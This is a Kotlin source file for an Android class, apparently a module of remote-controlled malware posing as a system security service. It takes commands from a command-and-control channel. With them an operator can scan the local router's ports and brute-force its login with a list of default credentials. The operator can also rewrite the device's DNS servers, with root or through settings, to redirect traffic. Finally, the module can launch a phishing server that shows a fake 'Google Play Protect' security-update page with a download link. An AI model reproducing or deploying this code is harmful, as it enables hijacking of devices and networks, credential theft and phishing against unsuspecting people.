package com.android.security.services.service.controllers

import android.content.Context
import android.os.Build
import android.provider.Settings
import com.android.security.services.transport.C2Output
import java.io.BufferedReader
import java.io.File
import java.io.InputStreamReader
import java.net.HttpURLConnection
import java.net.InetAddress
import java.net.NetworkInterface
import java.net.URL
import java.util.Collections

class DnsSpoofController(private val ctx: Context) {

    fun handleCommand(action: String, payload: String?, d: C2Output): Boolean {
        when (action) {
            "dns" -> handleDns(payload, d)
            "router" -> handleRouter(payload, d)
            "phish_server" -> handlePhishServer(payload, d)
            else -> return false
        }
        return true
    }

    private fun handleDns(payload: String?, d: C2Output) {
        val sub = payload?.trim()?.lowercase()
        when {
            sub == null || sub in listOf("check", "status", "info") -> {
                val sb = StringBuilder()
                sb.appendLine(":globe_with_meridians: **DNS Status**")
                sb.appendLine(getDnsInfo())
                d.sendMsg(sb.toString().trimEnd())
            }
            sub == "leak" || sub == "test" -> {
                testDnsLeak(d)
            }
            sub == "reset" -> {
                resetDns(d)
            }
            sub?.startsWith("set ") == true || sub?.startsWith("change ") == true -> {
                val dns = sub.split("\\s+".toRegex()).drop(1).firstOrNull()
                if (dns != null) setDns(dns, d) else d.sendMsg(":x: Usage: `!dns set <ip>`")
            }
            else -> d.sendMsg(":globe_with_meridians: **!dns**\n`!dns` — Show DNS info\n`!dns check` — Check current DNS\n`!dns leak` — DNS leak test\n`!dns set <ip>` — Change DNS\n`!dns reset` — Reset DNS to default")
        }
    }

    private fun handleRouter(payload: String?, d: C2Output) {
        val sub = payload?.trim()?.lowercase()
        when {
            sub == null || sub == "scan" || sub == "info" -> {
                d.sendMsg(":satellite: **Scanning local network...**")
                scanRouter(d)
            }
            sub == "creds" || sub == "default" -> {
                tryDefaultCreds(d)
            }
            else -> d.sendMsg(":satellite: **!router**\n`!router` — Scan gateway + DNS\n`!router creds` — Try default router creds")
        }
    }

    private fun handlePhishServer(payload: String?, d: C2Output) {
        val sub = payload?.trim()?.lowercase()
        when {
            sub == "start" || sub == "on" -> {
                startPhishServer(d)
            }
            sub == "stop" || sub == "off" -> {
                stopPhishServer(d)
            }
            else -> d.sendMsg(":fishing_pole_and_fish: **!phish_server**\n`!phish_server start` — Start fake update page on :8080\n`!phish_server stop` — Stop server")
        }
    }

    private fun getDnsInfo(): String {
        val sb = StringBuilder()
        try {
            val dns1 = getProp("net.dns1")
            val dns2 = getProp("net.dns2")
            val dns3 = getProp("net.dns3")
            sb.appendLine("`net.dns1`: ${dns1 ?: "N/A"}")
            sb.appendLine("`net.dns2`: ${dns2 ?: "N/A"}")
            sb.appendLine("`net.dns3`: ${dns3 ?: "N/A"}")
            val gateway = getProp("net.gateway") ?: getDefaultGateway()
            sb.appendLine("`Gateway`: ${gateway ?: "N/A"}")
            val iface = getActiveInterface()
            sb.appendLine("`Interface`: $iface")
            if (dns1 != null) {
                val knownSpoofed = checkKnownSpoofedDns(dns1)
                if (knownSpoofed != null) sb.appendLine(":warning: **DNS may be spoofed**: $knownSpoofed")
            }
        } catch (_: Exception) {
            sb.appendLine(":x: Could not read DNS info")
        }
        return sb.toString().trimEnd()
    }

    private fun getProp(name: String): String? {
        return try {
            val proc = Runtime.getRuntime().exec(arrayOf("getprop", name))
            val reader = BufferedReader(InputStreamReader(proc.inputStream))
            reader.readLine()?.takeIf { it.isNotBlank() }
        } catch (_: Exception) { null }
    }

    private fun getDefaultGateway(): String? {
        return try {
            val proc = Runtime.getRuntime().exec(arrayOf("sh", "-c", "ip route | grep default | awk '{print \$3}'"))
            BufferedReader(InputStreamReader(proc.inputStream)).readLine()?.trim()
        } catch (_: Exception) { null }
    }

    private fun getActiveInterface(): String {
        return try {
            val interfaces = NetworkInterface.getNetworkInterfaces()
            while (interfaces.hasMoreElements()) {
                val nif = interfaces.nextElement()
                if (nif.isUp && !nif.isLoopback && nif.name.startsWith("wlan")) {
                    return "${nif.name} (${nif.getHardwareAddress()?.joinToString(":") { "%02x".format(it) } ?: "N/A"})"
                }
            }
            "N/A"
        } catch (_: Exception) { "N/A" }
    }

    private fun checkKnownSpoofedDns(dns: String): String? {
        val knownLegit = listOf("8.8.8.8", "8.8.4.4", "1.1.1.1", "1.0.0.1", "208.67.222.222", "208.67.220.220", "9.9.9.9")
        if (dns in knownLegit) return null
        val parts = dns.split(".")
        if (parts.size == 4) {
            val first = parts[0].toIntOrNull() ?: return null
            if (first == 10 || first == 192 || first == 172 || first == 168) {
                return "LAN IP ($dns) — possible MITM via router"
            }
        }
        return null
    }

    private fun scanRouter(d: C2Output) {
        val sb = StringBuilder()
        try {
            val gateway = getDefaultGateway()
            if (gateway != null) {
                sb.appendLine("**Gateway**: $gateway")
                val reachable = InetAddress.getByName(gateway).isReachable(3000)
                sb.appendLine("**Reachable**: ${if (reachable) "✅" else "❌"}")
                if (reachable) {
                    val openPorts = scanPorts(gateway, listOf(80, 443, 8080, 8443, 22, 23, 21, 8443, 7547))
                    sb.appendLine("**Open Ports**: ${if (openPorts.isEmpty()) "None" else openPorts.joinToString(", ")}")
                    if (openPorts.contains(80) || openPorts.contains(443)) {
                        val server = getHttpServerHeader(gateway)
                        sb.appendLine("**Server**: ${server ?: "N/A"}")
                    }
                    val routerDns = getRouterDns(gateway)
                    if (routerDns != null) sb.appendLine("**Router DNS**: $routerDns")
                }
            } else {
                sb.appendLine(":x: No default gateway found")
            }
        } catch (e: Exception) {
            sb.appendLine(":x: Scan error: ${e.message?.take(60)}")
        }
        d.sendMsg(sb.toString().trimEnd())
    }

    private fun scanPorts(host: String, ports: List<Int>): List<Int> {
        val open = mutableListOf<Int>()
        for (port in ports) {
            try {
                val socket = java.net.Socket()
                socket.connect(java.net.InetSocketAddress(host, port), 1000)
                socket.close()
                open.add(port)
            } catch (_: Exception) {}
        }
        return open
    }

    private fun getHttpServerHeader(host: String): String? {
        return try {
            val url = URL("http://$host/")
            val conn = url.openConnection() as HttpURLConnection
            conn.connectTimeout = 3000
            conn.readTimeout = 3000
            conn.instanceFollowRedirects = false
            val server = conn.getHeaderField("Server") ?: conn.getHeaderField("WWW-Authenticate")
            conn.disconnect()
            server
        } catch (_: Exception) { null }
    }

    private fun getRouterDns(gateway: String): String? {
        return try {
            val url = URL("http://$gateway/")
            val conn = url.openConnection() as HttpURLConnection
            conn.connectTimeout = 3000
            conn.readTimeout = 3000
            val body = conn.inputStream.bufferedReader().use { it.readText() }
            conn.disconnect()
            val patterns = listOf(
                Regex("""(?:primary|dns1?|nameserver)[^>]*?>\s*(\d+\.\d+\.\d+\.\d+)""", RegexOption.IGNORE_CASE),
                Regex("""(\d+\.\d+\.\d+\.\d+)[^<]*?(?:primary|dns1?|nameserver)""", RegexOption.IGNORE_CASE)
            )
            for (pattern in patterns) {
                val match = pattern.find(body)?.groupValues?.get(1)
                if (match != null) return match
            }
            null
        } catch (_: Exception) { null }
    }

    private fun tryDefaultCreds(d: C2Output) {
        val gateway = getDefaultGateway() ?: run { d.sendMsg(":x: No gateway"); return }
        val creds = listOf(
            "admin:admin", "admin:password", "admin:1234", "admin:12345",
            "admin:123456", "root:root", "root:12345", "root:admin",
            "ubnt:ubnt", "user:user", "guest:guest", "support:support",
            "cisco:cisco", "netgear:netgear", "linksys:linksys", "asus:asus",
            "admin:epicrouter", "admin:changeme", "admin:motbro",
            "telecomadmin:admintelecom", "admin:meo", "Administrator:admin"
        )
        val found = mutableListOf<String>()
        for ((user, pass) in creds.map { it.split(":") }.map { it[0] to it[1] }) {
            try {
                val url = URL("http://$gateway/login.cgi?user=$user&pass=$pass")
                val conn = url.openConnection() as HttpURLConnection
                conn.connectTimeout = 2000
                conn.readTimeout = 2000
                if (conn.responseCode in 200..399) {
                    val body = conn.inputStream.bufferedReader().readText()
                    if (!body.contains("error", true) && !body.contains("fail", true) && !body.contains("invalid", true)) {
                        found.add("$user:$pass")
                    }
                }
                conn.disconnect()
            } catch (_: Exception) {}
            if (found.size >= 3) break
        }
        if (found.isNotEmpty()) {
            d.sendMsg(":warning: **Default credentials FOUND**:\n${found.joinToString("\n")}")
        } else {
            d.sendMsg(":shield: No default credentials found (or auth method not detected)")
        }
    }

    private fun setDns(dnsIp: String, d: C2Output) {
        try {
            val isValid = dnsIp.split(".").size == 4 && dnsIp.split(".").all { it.toIntOrNull()?.let { n -> n in 0..255 } == true }
            if (!isValid) { d.sendMsg(":x: Invalid IP: $dnsIp"); return }
            if (checkRoot()) {
                Runtime.getRuntime().exec(arrayOf("sh", "-c", "setprop net.dns1 $dnsIp")).waitFor()
                Runtime.getRuntime().exec(arrayOf("sh", "-c", "setprop net.dns2 8.8.8.8")).waitFor()
                d.sendMsg(":white_check_mark: **DNS changed** to $dnsIp (root)")
            } else {
                Settings.System.putString(ctx.contentResolver, "dns_server", dnsIp)
                Settings.Global.putString(ctx.contentResolver, "dns_server", dnsIp)
                d.sendMsg(":white_check_mark: **DNS written** to settings (may need reboot) or use VPN")
            }
        } catch (e: Exception) {
            d.sendMsg(":x: Failed to change DNS: ${e.message?.take(60)}")
        }
    }

    private fun resetDns(d: C2Output) {
        try {
            if (checkRoot()) {
                Runtime.getRuntime().exec(arrayOf("sh", "-c", "setprop net.dns1 ''")).waitFor()
                Runtime.getRuntime().exec(arrayOf("sh", "-c", "setprop net.dns2 ''")).waitFor()
            }
            Settings.System.putString(ctx.contentResolver, "dns_server", null)
            Settings.Global.putString(ctx.contentResolver, "dns_server", null)
            d.sendMsg(":white_check_mark: **DNS reset** to default")
        } catch (e: Exception) {
            d.sendMsg(":x: Failed to reset: ${e.message?.take(60)}")
        }
    }

    private fun testDnsLeak(d: C2Output) {
        try {
            val proc = Runtime.getRuntime().exec(arrayOf("sh", "-c", "nslookup google.com 2>&1 || dig google.com +short 2>&1 || getprop | grep dns"))
            val output = proc.inputStream.bufferedReader().readText()
            d.sendMsg(":mag: **DNS Leak Test**:\n```\n$output\n```")
        } catch (_: Exception) {
            val ips = listOf("8.8.8.8", "1.1.1.1")
            for (ip in ips) {
                try {
                    val addr = InetAddress.getByName("google.com")
                    d.sendMsg(":mag: **DNS resolves** google.com → ${addr.hostAddress}")
                    return
                } catch (_: Exception) {}
            }
            d.sendMsg(":x: DNS leak test failed")
        }
    }

    private var phishServerThread: Thread? = null

    private fun startPhishServer(d: C2Output) {
        if (phishServerThread?.isAlive == true) {
            d.sendMsg(":x: Phishing server already running on port 8080")
            return
        }
        phishServerThread = Thread {
            try {
                val serverSocket = java.net.ServerSocket(8080)
                d.sendMsg(":fishing_pole_and_fish: **Phishing server started** on http://0.0.0.0:8080")
                while (!Thread.currentThread().isInterrupted) {
                    val client = serverSocket.accept()
                    Thread {
                        try {
                            val reader = BufferedReader(InputStreamReader(client.getInputStream()))
                            val request = reader.readLine() ?: ""
                            val body = """<!DOCTYPE html>
<html><head><title>Update Required</title>
<meta name="viewport" content="width=device-width,initial-scale=1">
<style>
* { margin:0; padding:0; box-sizing:border-box; }
body { font-family:-apple-system,sans-serif; background:#f5f5f5; display:flex; justify-content:center; align-items:center; min-height:100vh; }
.card { background:white; border-radius:16px; padding:32px; text-align:center; box-shadow:0 4px 24px rgba(0,0,0,0.15); max-width:360px; width:90%; }
.logo { width:72px; height:72px; margin:0 auto 16px; border-radius:16px; }
h1 { font-size:20px; margin-bottom:8px; color:#333; }
p { font-size:14px; color:#666; margin-bottom:24px; }
.btn { display:block; width:100%; padding:14px; background:#4A90D9; color:white; border:none; border-radius:10px; font-size:16px; font-weight:600; cursor:pointer; text-decoration:none; }
.btn:hover { background:#357ABD; }
.footer { margin-top:16px; font-size:12px; color:#999; }
</style></head><body>
<div class="card">
<div class="logo" style="background:#4A90D9; display:flex; align-items:center; justify-content:center; font-size:36px; color:white;">&#x1F310;</div>
<h1>Security Update Required</h1>
<p>Your system is running an outdated version. An important security update is available.</p>
<a class="btn" href="/download">Update Now</a>
<div class="footer">Google Play Protect • v2.4.1</div>
</div></body></html>"""
                            val response = "HTTP/1.1 200 OK\r\nContent-Type: text/html\r\nContent-Length: ${body.toByteArray().size}\r\nConnection: close\r\n\r\n$body"
                            client.getOutputStream().write(response.toByteArray())
                            client.getOutputStream().flush()
                        } catch (_: Exception) {} finally {
                            try { client.close() } catch (_: Exception) {}
                        }
                    }.start()
                }
                serverSocket.close()
            } catch (_: Exception) {}
        }
        phishServerThread?.start()
    }

    private fun stopPhishServer(d: C2Output) {
        phishServerThread?.interrupt()
        phishServerThread = null
        d.sendMsg(":stop_button: **Phishing server stopped**")
    }

    private fun checkRoot(): Boolean {
        return try {
            val proc = Runtime.getRuntime().exec(arrayOf("sh", "-c", "id -u"))
            val uid = BufferedReader(InputStreamReader(proc.inputStream)).readLine()?.trim()
            uid == "0"
        } catch (_: Exception) { false }
    }
}
